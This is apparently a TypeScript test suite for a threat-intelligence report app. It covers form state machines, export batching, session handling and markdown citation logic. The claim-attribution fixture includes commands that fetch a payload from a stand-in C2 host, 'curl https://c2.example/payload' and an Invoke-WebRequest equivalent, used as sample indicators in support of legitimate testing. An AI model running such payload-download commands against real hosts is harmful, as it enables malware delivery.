import assert from 'node:assert/strict';
import test from 'node:test';
import { performance } from 'node:perf_hooks';
import React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { AppRouterContext } from 'next/dist/shared/lib/app-router-context.shared-runtime';
import { SearchParamsContext } from 'next/dist/shared/lib/hooks-client-context.shared-runtime';

import {
  canSubmitGenerateForm,
  createGenerateSubmissionState,
  generateSubmissionReducer,
  getGenerateSubmissionPresentation,
  isGenerateFormLocked,
} from '../src/lib/generate-submission-machine';
import {
  areAllVisibleSelected,
  getExportScopeState,
  reconcileVisibleSelection,
  toggleAllVisibleSelection,
} from '../src/lib/export-readiness';
import { applyClaimAttributions } from '../src/lib/claim-attribution';
import { getRouteQualityPresentation } from '../src/lib/route-quality';
import { SentrySearchAPI } from '../src/lib/api';
import { createClient, resetSupabaseClientCache } from '../src/lib/supabase';
import { SAMPLE_REPORT } from '../src/lib/sample-report';
import type { ClaimAttributionEntry, ExportConfig, ReportDetail, RoutePerformance } from '../src/lib/api-contracts';
import GeneratePage from '../src/app/generate/page';

// ---------------------------------------------------------------------------
// 1. Generate Console Submission & Navigation Lifecycle Machine
// ---------------------------------------------------------------------------

test('generate submission machine initializes empty or ready from initial target', () => {
  const empty = createGenerateSubmissionState('');
  assert.equal(empty.phase, 'empty');
  assert.equal(empty.target, '');
  assert.equal(empty.error, null);
  assert.equal(empty.reportId, null);
  assert.equal(canSubmitGenerateForm(empty), false);
  assert.equal(isGenerateFormLocked(empty), false);
  assert.equal(getGenerateSubmissionPresentation(empty).submitLabel, 'Generate report');

  const whitespace = createGenerateSubmissionState('   ');
  assert.equal(whitespace.phase, 'empty');

  const prefilled = createGenerateSubmissionState('  ShadowPad  ');
  assert.equal(prefilled.phase, 'ready');
  assert.equal(prefilled.target, 'ShadowPad');
  assert.equal(canSubmitGenerateForm(prefilled), true);
  assert.equal(isGenerateFormLocked(prefilled), false);

  const clamped = createGenerateSubmissionState('A'.repeat(300));
  assert.equal(clamped.target.length, 255);
  assert.equal(clamped.phase, 'ready');
});

test('generate submission machine locks controls through submitting and redirecting after creation succeeds', () => {
  let state = createGenerateSubmissionState('');

  // Cannot submit while empty
  assert.strictEqual(generateSubmissionReducer(state, { type: 'SUBMIT_START' }), state);

  // Applying a seed moves empty -> ready
  state = generateSubmissionReducer(state, { type: 'APPLY_SEED', target: 'SAP NetWeaver' });
  assert.equal(state.phase, 'ready');
  assert.equal(state.target, 'SAP NetWeaver');
  assert.equal(canSubmitGenerateForm(state), true);

  // Editing target preserves raw input including internal spaces
  state = generateSubmissionReducer(state, { type: 'EDIT_TARGET', target: 'Cobalt Strike ' });
  assert.equal(state.phase, 'ready');
  assert.equal(state.target, 'Cobalt Strike ');

  // Starting submission locks the console
  state = generateSubmissionReducer(state, { type: 'SUBMIT_START' });
  assert.equal(state.phase, 'submitting');
  assert.equal(state.error, null);
  assert.equal(canSubmitGenerateForm(state), false);
  assert.equal(isGenerateFormLocked(state), true);
  assert.equal(getGenerateSubmissionPresentation(state).submitLabel, 'Preparing research…');

  // Edits, seed clicks, and duplicate submits are ignored while submitting
  assert.strictEqual(
    generateSubmissionReducer(state, { type: 'EDIT_TARGET', target: 'Other' }),
    state,
  );
  assert.strictEqual(
    generateSubmissionReducer(state, { type: 'APPLY_SEED', target: 'StealC' }),
    state,
  );
  assert.strictEqual(generateSubmissionReducer(state, { type: 'SUBMIT_START' }), state);

  // Succeeding enters redirecting and stays permanently locked during route transition
  state = generateSubmissionReducer(state, { type: 'SUBMIT_SUCCEEDED', reportId: 'rep-999' });
  assert.equal(state.phase, 'redirecting');
  assert.equal(state.reportId, 'rep-999');
  assert.equal(canSubmitGenerateForm(state), false);
  assert.equal(isGenerateFormLocked(state), true);
  assert.equal(getGenerateSubmissionPresentation(state).submitLabel, 'Preparing research…');

  // Subsequent edits, seeds, retries, or stray failures cannot unlock redirecting state
  assert.strictEqual(
    generateSubmissionReducer(state, { type: 'EDIT_TARGET', target: 'BumbleBee' }),
    state,
  );
  assert.strictEqual(
    generateSubmissionReducer(state, { type: 'APPLY_SEED', target: 'ShadowPad' }),
    state,
  );
  assert.strictEqual(generateSubmissionReducer(state, { type: 'SUBMIT_START' }), state);
  assert.strictEqual(
    generateSubmissionReducer(state, { type: 'SUBMIT_FAILED', error: new Error('late') }),
    state,
  );
});

test('generate submission machine records failure, permits immediate retry, and clears error on edit', () => {
  const err = new Error('backend unavailable');
  let state = createGenerateSubmissionState('ShadowPad');

  // Cannot transition to succeeded or failed outside submitting
  assert.strictEqual(
    generateSubmissionReducer(state, { type: 'SUBMIT_SUCCEEDED', reportId: 'rep-1' }),
    state,
  );
  assert.strictEqual(
    generateSubmissionReducer(state, { type: 'SUBMIT_FAILED', error: err }),
    state,
  );

  state = generateSubmissionReducer(state, { type: 'SUBMIT_START' });
  state = generateSubmissionReducer(state, { type: 'SUBMIT_FAILED', error: err });
  assert.equal(state.phase, 'failed');
  assert.strictEqual(state.error, err);
  assert.equal(canSubmitGenerateForm(state), true);
  assert.equal(isGenerateFormLocked(state), false);
  assert.equal(getGenerateSubmissionPresentation(state).submitLabel, 'Generate report');

  // Immediate retry transitions failed -> submitting and clears error
  const retried = generateSubmissionReducer(state, { type: 'SUBMIT_START' });
  assert.equal(retried.phase, 'submitting');
  assert.equal(retried.error, null);

  // Editing target after failure clears stale error and updates phase
  const edited = generateSubmissionReducer(state, { type: 'EDIT_TARGET', target: 'AnyDesk' });
  assert.equal(edited.phase, 'ready');
  assert.equal(edited.target, 'AnyDesk');
  assert.equal(edited.error, null);

  const cleared = generateSubmissionReducer(state, { type: 'EDIT_TARGET', target: '   ' });
  assert.equal(cleared.phase, 'empty');
  assert.equal(cleared.error, null);
  assert.equal(canSubmitGenerateForm(cleared), false);
});

test('generate workspace SSR honors initial target query param and preserves surface contracts', () => {
  const client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  const workspace = GeneratePage().props.children;
  try {
    const html = renderToStaticMarkup(
      <AppRouterContext.Provider value={{ back() {}, forward() {}, refresh() {}, push() {}, replace() {}, prefetch() {}, bfcacheId: 'test' }}>
        <SearchParamsContext.Provider value={new URLSearchParams('target=ShadowPad')}>
          <QueryClientProvider client={client}>{workspace}</QueryClientProvider>
        </SearchParamsContext.Provider>
      </AppRouterContext.Provider>,
    );
    assert.match(html, /data-surface="generate-console"/);
    assert.match(html, /data-contract="Generate\.TargetSeedLibrary\.v1"/);
    assert.match(html, /data-contract="Generate\.ReportIncludes\.v1"/);
    assert.match(html, /value="ShadowPad"/);
    assert.match(html, /Generate report/);
  } finally {
    client.clear();
  }
});

// ---------------------------------------------------------------------------
// 2. Export Package Scope & Preparation Lifecycle Machine
// ---------------------------------------------------------------------------

test('export scope state machine resolves every explicit phase while preserving backwards compatibility', () => {
  const checking = getExportScopeState({
    loading: true,
    failed: false,
    matchingCount: 0,
    selectedCount: 0,
  });
  assert.equal(checking.phase, 'checking_scope');
  assert.equal(checking.isBusy, true);
  assert.equal(checking.canPrepare, false);
  assert.equal(checking.errorBanner, null);

  const unavailable = getExportScopeState({
    loading: false,
    failed: true,
    matchingCount: 0,
    selectedCount: 0,
  });
  assert.equal(unavailable.phase, 'scope_unavailable');
  assert.equal(unavailable.isBusy, false);
  assert.equal(unavailable.canPrepare, false);
  assert.equal(unavailable.errorBanner, null);

  const empty = getExportScopeState({
    loading: false,
    failed: false,
    matchingCount: 0,
    selectedCount: 0,
  });
  assert.equal(empty.phase, 'empty_scope');
  assert.equal(empty.isBusy, false);
  assert.equal(empty.canPrepare, false);
  assert.equal(empty.packageScope, '0 records');
  assert.equal(empty.readinessStatus, 'Nothing ready');
  assert.equal(empty.actionLabel, 'No package to prepare');

  const ready = getExportScopeState({
    loading: false,
    failed: false,
    matchingCount: 4,
    selectedCount: 2,
    maxReports: 10,
  });
  assert.equal(ready.phase, 'ready');
  assert.equal(ready.isBusy, false);
  assert.equal(ready.canPrepare, true);
  assert.equal(ready.recordCount, 2);
  assert.equal(ready.packageScope, '2 records selected');
  assert.equal(ready.actionLabel, 'Prepare package');
  assert.equal(ready.errorBanner, null);

  const preparing = getExportScopeState({
    loading: false,
    failed: false,
    matchingCount: 4,
    selectedCount: 2,
    maxReports: 10,
    preparing: true,
  });
  assert.equal(preparing.phase, 'preparing_package');
  assert.equal(preparing.isBusy, true);
  assert.equal(preparing.canPrepare, false);
  assert.equal(preparing.actionLabel, 'Preparing package…');
  assert.equal(preparing.errorBanner, null);

  const blocked = getExportScopeState({
    loading: false,
    failed: false,
    matchingCount: 4,
    selectedCount: 2,
    maxReports: 10,
    blockedCount: 1,
  });
  assert.equal(blocked.phase, 'eligibility_blocked');
  assert.equal(blocked.isBusy, false);
  assert.equal(blocked.canPrepare, false);
  assert.match(blocked.errorBanner ?? '', /1 selected record is no longer eligible for handoff/);

  const blockedPlural = getExportScopeState({
    loading: false,
    failed: false,
    matchingCount: 4,
    selectedCount: 2,
    maxReports: 10,
    blockedCount: 3,
  });
  assert.equal(blockedPlural.phase, 'eligibility_blocked');
  assert.match(blockedPlural.errorBanner ?? '', /3 selected records are no longer eligible for handoff/);

  const failed = getExportScopeState({
    loading: false,
    failed: false,
    matchingCount: 4,
    selectedCount: 0,
    maxReports: 10,
    exportFailed: true,
  });
  assert.equal(failed.phase, 'package_failed');
  assert.equal(failed.isBusy, false);
  assert.equal(failed.canPrepare, true);
  assert.match(failed.errorBanner ?? '', /The export package could not be prepared/);

  const noLayers = getExportScopeState({
    loading: false,
    failed: false,
    matchingCount: 4,
    selectedCount: 2,
    maxReports: 10,
    hasSelectedContentLayers: false,
  });
  assert.equal(noLayers.phase, 'no_content_layers');
  assert.equal(noLayers.isBusy, false);
  assert.equal(noLayers.canPrepare, false);
  assert.match(noLayers.readinessDescription, /at least one/i);
});

test('export selection helpers reconcile stale IDs and toggle strictly against visible report IDs', () => {
  // Stale IDs from a previous refetch are dropped; duplicates are collapsed
  assert.deepEqual(
    reconcileVisibleSelection(['stale-1', 'rep-b', 'stale-2', 'rep-b'], ['rep-a', 'rep-b']),
    ['rep-b'],
  );

  // Even when stale selection count equals visible length, toggleAllVisibleSelection selects the actual visible IDs
  assert.equal(areAllVisibleSelected(['stale-1', 'stale-2'], ['rep-a', 'rep-b']), false);
  assert.deepEqual(
    toggleAllVisibleSelection(['stale-1', 'stale-2'], ['rep-a', 'rep-b']),
    ['rep-a', 'rep-b'],
  );

  // Once all visible IDs are selected, toggling clears selection
  assert.equal(areAllVisibleSelected(['rep-a', 'rep-b'], ['rep-a', 'rep-b']), true);
  assert.deepEqual(toggleAllVisibleSelection(['rep-a', 'rep-b'], ['rep-a', 'rep-b']), []);

  // Empty visible list always reconciles and toggles to []
  assert.equal(areAllVisibleSelected([], []), false);
  assert.deepEqual(toggleAllVisibleSelection(['rep-a'], []), []);
});

// ---------------------------------------------------------------------------
// 3. O(M + C) Claim Attribution & Binary-Searched Code Ranges
// ---------------------------------------------------------------------------

test('applyClaimAttributions preserves exact semantics across fences, inline code, overlaps, duplicates, and badges', () => {
  const markdown = [
    '# Threat Profile',
    '',
    '```bash',
    'curl https://c2.example/payload',
    'echo `not inline inside fence`',
    '```',
    '',
    '~~~powershell',
    'Invoke-WebRequest https://c2.example/payload',
    '~~~',
    '',
    'Observed indicator `c2.example/payload` during triage.',
    'Partial inline match `prefix c2.example/other suffix` must stay untouched.',
    'Duplicate claim appears once here and once later.',
    'Duplicate claim appears once here and once later.',
    'Shorter overlap phrase inside a longer overlapping claim sentence.',
    'Apply network segmentation across critical servers.',
    'Uses `svchost.exe` to launch staged payload.',
  ].join('\n');

  const claims: ClaimAttributionEntry[] = [
    { claim_class: 'detection_indicator', claim: 'curl https://c2.example/payload', source_ids: ['S1'] },
    { claim_class: 'detection_indicator', claim: 'c2.example/payload', source_ids: ['S2', 'S3'] },
    { claim_class: 'detection_indicator', claim: 'c2.example/other', source_ids: ['S4'] },
    { claim_class: 'threat_activity', claim: 'Duplicate claim appears once here and once later.', source_ids: ['S5'] },
    { claim_class: 'threat_activity', claim: 'Shorter overlap phrase', source_ids: ['S6'] },
    { claim_class: 'threat_activity', claim: 'Shorter overlap phrase inside a longer overlapping claim sentence.', source_ids: ['S7'] },
    {
      claim_class: 'mitigation_action',
      claim: 'Apply network segmentation across critical servers.',
      source_ids: [],
      evidence_role: 'general_practice',
    },
    { claim_class: 'forensic_artifact', claim: 'Uses `svchost.exe` to launch staged payload.', source_ids: ['S8'] },
    { claim_class: 'threat_activity', claim: '   ', source_ids: ['S9'] },
  ];

  const attributed = applyClaimAttributions(markdown, claims);

  // Fenced code blocks remain untouched
  assert.match(attributed, /```bash\ncurl https:\/\/c2\.example\/payload\necho `not inline inside fence`\n```/);
  assert.match(attributed, /~~~powershell\nInvoke-WebRequest https:\/\/c2\.example\/payload\n~~~/);

  // Exact inline code match gets citation outside the backticks
  assert.match(attributed, /Observed indicator `c2\.example\/payload` \[S2\]\(#source-S2\) \[S3\]\(#source-S3\) during triage\./);

  // Partial inline code match is skipped
  assert.match(attributed, /Partial inline match `prefix c2\.example\/other suffix` must stay untouched\./);
  assert.doesNotMatch(attributed, /#source-S4/);

  // Duplicate claim is cited only on its first occurrence
  assert.equal((attributed.match(/#source-S5/g) ?? []).length, 1);

  // Longer overlapping claim wins over shorter sub-claim
  assert.match(attributed, /Shorter overlap phrase inside a longer overlapping claim sentence\. \[S7\]\(#source-S7\)/);
  assert.doesNotMatch(attributed, /#source-S6/);

  // General practice badge renders without source links
  assert.match(attributed, /Apply network segmentation across critical servers\. \*\*General practice\*\*/);

  // Claim containing inline code span is attributed cleanly
  assert.match(attributed, /Uses `svchost\.exe` to launch staged payload\. \[S8\]\(#source-S8\)/);
});

test('applyClaimAttributions scales linearly on large markdown profiles with many fences and claims', () => {
  const sectionCount = 300;
  const sections: string[] = [];
  const claims: ClaimAttributionEntry[] = [];

  for (let i = 0; i < sectionCount; i += 1) {
    const claimText = `Observed threat telemetry signature alpha-${i} across monitored enterprise hosts`;
    sections.push(
      `## Section ${i}`,
      '',
      '```yara',
      `rule sig_${i} { strings: $a = "${claimText}" condition: $a }`,
      '```',
      '',
      `Inline token \`tok_${i}\` and narrative finding: ${claimText}.`,
      '',
    );
    claims.push({
      claim_class: 'detection_indicator',
      claim: claimText,
      source_ids: [`S${(i % 12) + 1}`],
    });
  }

  const largeMarkdown = sections.join('\n');
  assert.ok(largeMarkdown.length > 60_000);

  const startedAt = performance.now();
  const result = applyClaimAttributions(largeMarkdown, claims);
  const elapsedMs = performance.now() - startedAt;

  // Every narrative claim outside fences is cited once; fenced copies stay untouched
  assert.match(result, /alpha-0 across monitored enterprise hosts \[S1\]\(#source-S1\)\./);
  assert.match(result, /alpha-299 across monitored enterprise hosts \[S12\]\(#source-S12\)\./);
  assert.match(result, /rule sig_0 \{ strings: \$a = "Observed threat telemetry signature alpha-0 across monitored enterprise hosts" condition: \$a \}/);
  assert.ok(elapsedMs < 1000, `Expected linear attribution under 1000ms, took ${elapsedMs.toFixed(1)}ms`);
});

// ---------------------------------------------------------------------------
// 4. Coalesced Session Token Reads & Bounded Batch Export Concurrency
// ---------------------------------------------------------------------------

test('SentrySearchAPI coalesces concurrent session reads and refreshes on subsequent requests', async () => {
  const prevUrl = process.env.NEXT_PUBLIC_SUPABASE_URL;
  const prevKey = process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY;
  process.env.NEXT_PUBLIC_SUPABASE_URL = 'https://example.supabase.co';
  process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY = 'anon-test-key';
  resetSupabaseClientCache();

  try {
    let sessionCalls = 0;
    let currentToken: string | null = 'token-initial';
    const seenAuthHeaders: Array<string | undefined> = [];

    const fakeSupabase = {
      auth: {
        getSession: async () => {
          sessionCalls += 1;
          await new Promise((resolve) => setTimeout(resolve, 15));
          return {
            data: {
              session: currentToken ? { access_token: currentToken } : null,
            },
          };
        },
      },
    };

    const client = new SentrySearchAPI({
      supabaseFactory: () => fakeSupabase as unknown as ReturnType<typeof createClient>,
      adapter: async (config) => {
        seenAuthHeaders.push(config.headers?.Authorization as string | undefined);
        return {
          data: { status: 'ok', database: 'connected' },
          status: 200,
          statusText: 'OK',
          headers: {},
          config,
        };
      },
    });

    // Three concurrent requests in the same tick coalesce into one getSession() call
    await Promise.all([
      client.healthCheck(),
      client.healthCheck(),
      client.healthCheck(),
    ]);
    assert.equal(sessionCalls, 1);
    assert.deepEqual(seenAuthHeaders, [
      'Bearer token-initial',
      'Bearer token-initial',
      'Bearer token-initial',
    ]);

    // Subsequent request after settlement observes refreshed session
    currentToken = 'token-refreshed';
    await client.healthCheck();
    assert.equal(sessionCalls, 2);
    assert.equal(seenAuthHeaders[3], 'Bearer token-refreshed');

    // Subsequent request after sign-out observes null session without stale token
    currentToken = null;
    await client.healthCheck();
    assert.equal(sessionCalls, 3);
    assert.equal(seenAuthHeaders[4], undefined);
  } finally {
    resetSupabaseClientCache();
    if (prevUrl === undefined) delete process.env.NEXT_PUBLIC_SUPABASE_URL;
    else process.env.NEXT_PUBLIC_SUPABASE_URL = prevUrl;
    if (prevKey === undefined) delete process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY;
    else process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY = prevKey;
  }
});

test('exportReports fetches multi-batch chunks with bounded concurrency of 3 in deterministic order', async () => {
  const totalReports = 550; // 6 batches of 100/100/100/100/100/50
  const ids = Array.from({ length: totalReports }, (_, index) => `rep-${index + 1}`);
  let inFlight = 0;
  let maxObservedInFlight = 0;
  let batchIndex = 0;

  const client = new SentrySearchAPI({
    adapter: async (req) => {
      assert.equal(req.method, 'post');
      assert.equal(req.url, '/api/reports/batch');
      const body = JSON.parse(String(req.data)) as { report_ids: string[] };
      const currentBatch = batchIndex;
      batchIndex += 1;

      inFlight += 1;
      maxObservedInFlight = Math.max(maxObservedInFlight, inFlight);
      // Deliberately resolve earlier batches slower than later batches to verify order preservation
      const delayMs = Math.max(5, (6 - currentBatch) * 8);
      await new Promise((resolve) => setTimeout(resolve, delayMs));
      inFlight -= 1;

      const reports: ReportDetail[] = body.report_ids.map((id) => ({
        ...SAMPLE_REPORT,
        id,
        tool_name: `Tool ${id}`,
        eligible_for_handoff: true,
      }));
      return {
        data: { reports },
        status: 200,
        statusText: 'OK',
        headers: {},
        config: req,
      };
    },
  });

  const exportConfig: ExportConfig = {
    format: 'json',
    include_content: false,
    include_metadata: false,
    include_tags: false,
    include_sources: false,
    selected_reports: ids,
    max_reports: 1000,
  };

  const exported = JSON.parse(await client.exportReports(exportConfig)) as {
    reports: Array<{ id: string }>;
  };

  assert.equal(batchIndex, 6);
  assert.ok(maxObservedInFlight > 1, `Expected concurrent batch fetching, observed max in-flight ${maxObservedInFlight}`);
  assert.ok(maxObservedInFlight <= 3, `Expected bounded concurrency <= 3, observed ${maxObservedInFlight}`);
  assert.deepEqual(
    exported.reports.map((report) => report.id),
    ids,
  );
});

// ---------------------------------------------------------------------------
// 5. Route Quality Set Lookup
// ---------------------------------------------------------------------------

test('getRouteQualityPresentation uses set membership cleanly across binary and legacy routes', () => {
  const labels = {
    primary: 'Requested synthesis route',
    fallback: 'Fallback synthesis route',
    legacy_aggregate: 'Legacy aggregate route',
    unrecorded: 'Legacy / unrecorded',
  } as const;

  const routes: RoutePerformance[] = [
    {
      route: 'primary',
      report_count: 30,
      scored_report_count: 0,
      runtime_recorded_count: 30,
      avg_quality_score: null,
      avg_processing_time_ms: 12000,
      quality_half_width: null,
      quality_interval: null,
      distinguishable_from: [],
      evaluated_v2_count: 30,
      gate_passed_count: 27,
      pass_rate: 0.9,
      pass_rate_half_width: 0.1,
      pass_rate_interval: [0.8, 1.0],
      pass_rate_distinguishable_from: ['fallback'],
    },
    {
      route: 'fallback',
      report_count: 30,
      scored_report_count: 0,
      runtime_recorded_count: 30,
      avg_quality_score: null,
      avg_processing_time_ms: 14000,
      quality_half_width: null,
      quality_interval: null,
      distinguishable_from: [],
      evaluated_v2_count: 30,
      gate_passed_count: 15,
      pass_rate: 0.5,
      pass_rate_half_width: 0.1,
      pass_rate_interval: [0.4, 0.6],
      pass_rate_distinguishable_from: ['primary'],
    },
    {
      route: 'legacy_aggregate',
      report_count: 15,
      scored_report_count: 15,
      runtime_recorded_count: 15,
      avg_quality_score: 4.2,
      avg_processing_time_ms: 15000,
      quality_half_width: 0.4,
      quality_interval: [3.8, 4.6],
      distinguishable_from: ['unrecorded'],
      evaluated_v2_count: 0,
    },
    {
      route: 'unrecorded',
      report_count: 10,
      scored_report_count: 10,
      runtime_recorded_count: 10,
      avg_quality_score: 3.1,
      avg_processing_time_ms: 16000,
      quality_half_width: 0.4,
      quality_interval: [2.7, 3.5],
      distinguishable_from: ['legacy_aggregate'],
      evaluated_v2_count: 0,
    },
  ];

  assert.equal(getRouteQualityPresentation(routes[0], routes, labels).indistinguishableNote, null);
  assert.equal(getRouteQualityPresentation(routes[2], routes, labels).indistinguishableNote, null);
});
